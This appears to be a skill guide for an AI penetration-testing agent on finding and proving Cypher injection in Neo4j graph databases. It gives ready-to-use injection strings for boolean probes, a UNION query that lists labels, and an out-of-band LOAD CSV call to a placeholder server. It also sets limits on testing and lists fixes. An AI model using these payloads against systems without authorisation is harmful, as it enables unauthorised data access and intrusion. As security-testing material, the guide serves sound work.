---
name: graph-databases
description: "Cypher injection in Neo4j and other graph databases. Use when an error says Neo.ClientError.Statement.SyntaxError, MATCH or Cypher, or the target shows relations, networks or recommendations."
metadata:
  user-invocable: "true"
  credit: "written for osm"
---

# Cypher injection (Neo4j)

Like SQL injection, in another language: your text becomes part of a query such as  MATCH (u:User {name:'TEXT'}) RETURN u . SQL payloads
mostly fail here, so a clean sqlmap run says nothing.

Recognise
- Errors: Neo.ClientError.Statement.SyntaxError, "Invalid input", "Variable `x` not defined". They often print the query: read it, it shows how to fit in.
- Ports 7474 and 7687, answers with nodes and relationships, products about networks, fraud, families or recommendations.

The language, where it differs from SQL
- Comment: // to the end of the line, or /* */. Not -- and not #.
- A quote inside text is written \' . Doubling it does not work. Texts join with + .
- No SLEEP or WAIT. Don't test by time.
- UNION needs the same column names on both sides.

Test
1. Does the quote count?   x'   gives an error, and   x'+'   gives the same as   x   . In a number field: 2-1 gives the same as 1.
   Try " as well: both kinds of quotes are used.
2. True and false. In a WHERE ... = 'TEXT' :
   x' AND 1=1 //      as x
   x' AND 1=2 //      nothing
   In a map {name:'TEXT'} close it first:   x'}) WHERE 1=1 RETURN u //     with the variable's name from the error. What followed on the same
   line is cut off, so you have to write the RETURN yourself, with the columns that the app expects.
3. Read a little, to show what is possible. In a WHERE, with the query's column called name (in a map start with x'}) ):
   x' RETURN u.name AS name UNION CALL db.labels() YIELD label RETURN label AS name //
   The list of labels is enough. To show data, take one field of your second test account.
4. Calls to the outside (ask the user first, and only to your own address):
   x' LOAD CSV FROM 'https://YOUR_SERVER/zq7' AS l RETURN l //
   A call that arrives proves the injection when the page shows nothing. More on reaching inner hosts: ssrf.
5. Text that is used as a label, a relation type or a sort field can't be a parameter. So look at sort=, type=, label= and field= first:
   developers join these by hand even when the values are safe.

Never
- SET, CREATE, MERGE, DELETE, DETACH DELETE, DROP. And no OR 1=1 when the request changes something: it would then change all nodes.

False positives
- The same error for every special character, also in a field that is never searched: an input check, not the database.
- Errors about "parse" or "Lucene" in a search box: that is the full-text language. Only Cypher's own error counts.
- x' finds nothing and gives no error: most likely safe.

Other graph databases: Gremlin (g.V()) and SPARQL (SELECT ?s) have their own languages. The same idea: find the end of the text, compare two inputs
that mean the same.

Proof
- The pair from step 1 or 2, twice, with both answers; then the list of labels or one field of your own second account.

Do not report
- An error text alone, an open port 7474 with a login page.

Fix
- Parameters for values ($name). For labels and fields a fixed list. A database user that can only read, LOAD CSV and APOC switched off or limited.
